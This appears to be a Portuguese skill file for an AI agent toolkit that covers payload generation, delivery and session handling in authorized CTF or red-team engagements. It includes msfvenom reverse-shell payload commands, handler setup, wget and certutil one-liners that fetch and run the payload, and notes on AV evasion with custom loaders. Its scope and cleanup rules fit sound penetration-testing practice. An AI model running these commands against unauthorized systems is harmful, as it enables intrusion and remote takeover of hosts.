---
name: payload-delivery
description: >
  Planeje geração, entrega e validação de payload de teste em CTF ou red team
  autorizado, com listener, formato e limpeza. Para analisar amostra suspeita use
  malware-analysis; após acesso confirmado use post-exploitation.
---

# Payload Delivery Skill

Guia de metodologia para a cadeia **gerar → entregar → executar → receber** um payload em um host que
você está autorizado a atacar (CTF, laboratório, pentest com escopo e ROE). O foco é operacional e de
decisão: qual formato de payload para qual alvo, como montar o handler, como entregar e como validar a
execução. Usa frameworks públicos consagrados (Metasploit, Sliver). **Não** há aqui código de malware
inédito nem evasão voltada a uso malicioso — só o que um operador de red team usa dentro de um escopo.

Pré-condição ética e legal: só gere e execute payload contra alvo com autorização explícita. Os limites
são os de `docs/engagement-contract.md`. Fora de escopo, pare.

Registre no contrato do engajamento o hash do artefato, destino, listener,
janela e remoção prevista. Encerre o handler e confirme a limpeza do alvo ao
fim da prova; ver `docs/engagement-contract.md`.

---

## Quando usar e quando não usar

**Use** quando já existe um vetor de execução num host em escopo (RCE, upload, SSH, tarefa) e falta
planejar a cadeia: formato do payload de teste, listener, entrega, validação do callback e limpeza.
Inclui replanejar quando um controle (antivírus, egress) barrou a tentativa anterior.

**Não use:**

| Situação | Vai para |
|---|---|
| Arquivo suspeito a classificar (o que faz, família, IOCs) | `malware-analysis` |
| Sessão já obtida: impacto, credenciais, movimento lateral | `post-exploitation` |
| Ainda não há vetor de execução no alvo | `web-exploitation`, `progression` ou a skill que abre o acesso |
| Elevar privilégio no host | `privesc-linux` ou `privesc-windows` |
| O callback não chega por falta de rota entre alvo e atacante | `pivoting-tunneling` |
| Escopo ou regras do exercício indefinidos | `engagement-recon` |

---

## Entrada exigida

| Entrada | Se faltar |
|---|---|
| Autorização explícita para o alvo, com exploração e upload de artefato entre as técnicas permitidas, conforme `docs/engagement-contract.md` | Pare: fora de escopo não se gera nem se entrega payload; volte a `engagement-recon` |
| Vetor de execução já confirmado no alvo (como o artefato vai rodar) | Pare: volte à skill que abre o acesso ou a `progression` |
| Perfil do alvo: SO, arquitetura, egress, AV/EDR | Levante na etapa 3.1 antes de gerar |
| Listener aprovado: IP e porta do seu host alcançáveis pelo alvo, dentro da janela | Sem rota: `pivoting-tunneling`; sem aprovação: pergunte |
| Plano de limpeza escrito antes da entrega: caminho do artefato no alvo, hash, como remover, como encerrar handler e servidor de entrega | Escreva-o antes de entregar; sem plano de limpeza não entregue |

---

## 1. Conceitos mínimos

- **Payload vs listener/handler.** O payload roda no alvo; o handler escuta no seu host e recebe a
  conexão. Staged (baixa o stage em 2 etapas, menor) vs stageless (tudo num artefato, mais robusto por
  rede instável/NAT).
- **Bind vs reverse.** Reverse shell (alvo conecta de volta a você) é o padrão: atravessa NAT/firewall
  de saída. Bind (você conecta ao alvo) só quando há porta de entrada acessível.
- **Formato segue o alvo.** O artefato precisa ser executável no contexto que você controla: `.exe`/`.dll`
  no Windows, `.elf` no Linux, shellcode cru para injeção, ou script (`.ps1`, `.py`, `.sh`, macro) quando
  há um interpretador disponível.
- **Shell simples vs implante.** `nc`/shell reverso basta para CTF; um implante (Meterpreter, Sliver)
  dá sessão com pós-exploração (upload, pivot, token) e sobrevive melhor.
- **Catch antes de fire.** O handler sobe **antes** de o payload executar; senão a conexão se perde.

---

## 2. Ferramentas essenciais

| Ferramenta | Uso |
|---|---|
| `msfvenom` | Gerar payload em qualquer formato/arquitetura |
| `msfconsole` (`exploit/multi/handler`) | Receber sessões Meterpreter/shell |
| Sliver (`sliver-server`, `sliver-client`) | C2 público para red team: implantes, listeners, pivot |
| `nc`/`ncat`, `socat` | Listener simples para shell reverso cru |
| `rlwrap` | Dar histórico/edição ao shell recebido |
| `python3 -m http.server`, `impacket-smbserver`, `certutil`/`wget`/`curl` | Entrega do artefato ao alvo |
| `pwncat-cs` | Listener com upgrade automático de TTY e utilidades de pós-exploração |

Instalação: Metasploit e msfvenom vêm no Kali; Sliver é release única do GitHub (BishopFox). Confirme a
arquitetura do alvo (`x86`/`x64`/`arm`) antes de gerar.

**Estado de verificação (2026-11-26).** `conferido` (opções batem com `--help` e com `msfvenom -l
payloads` / `-l formats`, sem gerar artefato nem executar contra alvo) em Kali Rolling: `msfvenom` e
`msfconsole` (Metasploit 6.5.7; payloads, formatos, `exploit/multi/handler` e `ExitOnSession` existem),
`impacket-smbserver` (impacket 0.13.1, `-smb2support`), `python3 -m http.server` (3.14), `wget` 1.25.0,
`socat` 1.8.1.3. `não instalado` no sistema de conferência: `ncat` (há o `nc` tradicional, que aceita
`-lvnp`), `rlwrap`, `pwncat-cs`, Sliver. `não verificado`: `certutil` (Windows), os comandos do Sliver
e a entrega e o callback contra alvo. Em outro sistema ou versão, confira `--help` antes de usar.

---

## 3. Metodologia

### 3.1 Etapa 1 — perfilar o alvo
Antes de gerar qualquer coisa, responda: SO e arquitetura? Como o artefato vai **executar** (upload+run,
interpretador presente, serviço que carrega DLL)? Há egress para o seu host (porta/protocolo de saída
liberado)? AV/EDR presente? As respostas definem formato, protocolo e se precisa evasão.

### 3.2 Etapa 2 — escolher payload e formato

| Alvo / contexto | Formato típico (msfvenom `-f` / payload) |
|---|---|
| Windows executável | `-f exe` / `windows/x64/meterpreter/reverse_tcp` |
| Windows, carregado por serviço/app | `-f dll` |
| Windows com PowerShell | `-f psh`/`psh-reflection` ou payload `.ps1` |
| Linux executável | `-f elf` / `linux/x64/meterpreter/reverse_tcp` |
| Injeção em processo / loader próprio | `-f raw` (shellcode) ou `-f c`/`-f py` |
| Web app com upload/RCE | webshell ou reverse shell em script (ver `web-exploitation`) |

Prefira **stageless** (`_reverse_tcp` vs `reverse_https` staged) em rede instável; prefira `https` quando
precisa parecer tráfego normal e atravessar inspeção.

### 3.3 Etapa 3 — gerar (exemplos padrão)

```
# Windows exe, Meterpreter reverse TCP
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=443 -f exe -o payload.exe

# Linux elf
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=443 -f elf -o payload.elf

# Shellcode cru para um loader próprio
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=443 -f raw -o sc.bin
```

`LHOST` é o IP onde **seu** handler escuta (na VPN do engajamento, use o IP da `tun`). Confirme com
`ip a`.

### 3.4 Etapa 4 — subir o handler (antes de executar)

```
# Meterpreter
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; \
  set LHOST <ip>; set LPORT 443; set ExitOnSession false; run -j"

# Shell cru
ncat -lvnp 443        # ou: pwncat-cs -lp 443
```

Com Sliver: `profiles new` + `generate` para o implante, `http`/`mtls` listener, sessão aparece no
`sliver-client`.

### 3.5 Etapa 5 — entregar e executar
Entrega é só transporte do arquivo até o alvo, usando o acesso que você já tem (RCE web, SSH, SMB, share):

```
# servir
python3 -m http.server 80            # ou impacket-smbserver share . -smb2support
# baixar no alvo (exemplos por SO)
# Windows: certutil -urlcache -f http://<ip>/payload.exe payload.exe  &  .\payload.exe
# Linux:   wget http://<ip>/payload.elf -O /tmp/p; chmod +x /tmp/p; /tmp/p
```

A execução depende do vetor que te deu acesso (comando via RCE, tarefa agendada, serviço). Não há "truque"
universal — é o degrau que `progression` e as skills de privesc já abriram.

### 3.6 Etapa 6 — estabilizar a sessão
Shell cru → TTY interativo (`pwncat` faz sozinho; manual: `python3 -c 'import pty;pty.spawn("/bin/bash")'`,
depois `stty raw -echo; fg`). Com Meterpreter/Sliver, migre para processo estável e siga para
`post-exploitation`.

---

## 4. Noções de evasão (o mínimo honesto para o teste)

Evasão aqui é para **medir** a eficácia do controle no engajamento, não para distribuir malware.

- **Encoders do msfvenom (`-e`) não são AV bypass.** `shikata_ga_nai` ofusca bytes, mas assinaturas
  modernas pegam o stub. Não confie neles como evasão.
- **O que realmente muda o jogo** é a técnica de carregamento (shellcode runner próprio, execução em
  memória) e a reputação do binário — assunto de OSEP. Para o laboratório, gere um loader simples em
  C/C#/Go que leia o shellcode de `-f raw`; isso é padrão de curso de red team.
- **Formato "limpo":** payload `https` stageless costuma passar melhor que `exe` staged em TCP.
- Se o objetivo é só CTF, evasão geralmente é desnecessária — não gaste tempo nisso antes de precisar.

Não implemente nem oriente técnicas cujo propósito seja persistência furtiva fora do escopo, dano, ou
disseminação. Isso sai do que uma skill cobre.

---

## 5. Critério de saída

Saia quando houver um veredito (um dos três abaixo) e todas as condições seguintes:

- O registro de evidência tem hash do artefato, payload e formato, `LHOST`/`LPORT`, método de entrega,
  caminho no alvo e horário.
- O servidor de entrega (`http.server`, `smbserver`) foi encerrado; o handler foi encerrado, ou a
  sessão foi entregue à skill seguinte com o handler anotado como ainda aberto.
- O artefato foi removido do alvo e a remoção foi conferida (listar o caminho), ou a permanência está
  registrada com motivo e prazo.
- Pare também quando a prova já for suficiente, no primeiro sinal de instabilidade do alvo ou no fim
  da janela.

**Vereditos:**

- **Sessão obtida**: handler recebeu a conexão, você executa comandos no contexto esperado. Registre
  usuário, host, integridade/privilégio.
- **Payload entregue mas sem callback**: diagnostique em ordem — egress bloqueado? LHOST/LPORT errados?
  arquitetura incompatível? AV matou o artefato? (teste cada hipótese, não troque tudo de uma vez).
- **Bloqueado por controle**: documente como finding (o controle funcionou) e tente vetor/formato
  alternativo dentro do escopo.

---

## 6. Fluxo resumido

1. Perfilar alvo (SO, arch, egress, como executa, AV).
2. Escolher payload + formato + protocolo.
3. Gerar com msfvenom/Sliver.
4. Subir o handler **primeiro**.
5. Entregar e executar pelo vetor já conquistado.
6. Estabilizar a sessão.
7. Limpar: remover o artefato, encerrar servidor de entrega e handler, registrar (seção 5).

---

## 7. Armadilhas e erros comuns

- **Executar antes de subir o handler** — a primeira conexão (e às vezes a única) se perde.
- **LHOST errado** — usar IP da interface errada (LAN em vez da `tun` da VPN) é a falha nº 1 de "não
  recebi shell".
- **Arquitetura trocada** — payload x64 em processo x86 (ou vice-versa) não roda; confira.
- **Confiar em encoder como AV bypass** — não é.
- **Shell cru sem TTY** — `sudo`, `ssh`, editores e Ctrl-C quebram; estabilize cedo.
- **Gerar fora de escopo** — payload contra alvo não autorizado não se justifica em nenhuma hipótese.

---

## 8. Próxima skill

- Sessão obtida e estabilizada: `post-exploitation`.
- Sessão de usuário comum e a pergunta é elevar: `privesc-linux` ou `privesc-windows`.
- Sem callback por falta de rota ou egress: `pivoting-tunneling`.
- Bloqueado por controle e sem alternativa dentro do escopo: registre o finding e vá a `report-retest`;
  se o trabalho travou, `progression`.

---

## Referências

- [Offensive Security — msfvenom](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
- [Metasploit Unleashed](https://www.offsec.com/metasploit-unleashed/)
- [Sliver C2 — wiki](https://sliver.sh/docs)
- [HackTricks — Shells / Reverse Shell](https://book.hacktricks.xyz/generic-methodologies-and-resources/shells/full-ttys)
- [PayloadsAllTheThings — Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- Skills correlatas: `progression`, `post-exploitation`, `privesc-linux`,
  `privesc-windows`, `web-exploitation`, `malware-analysis`.
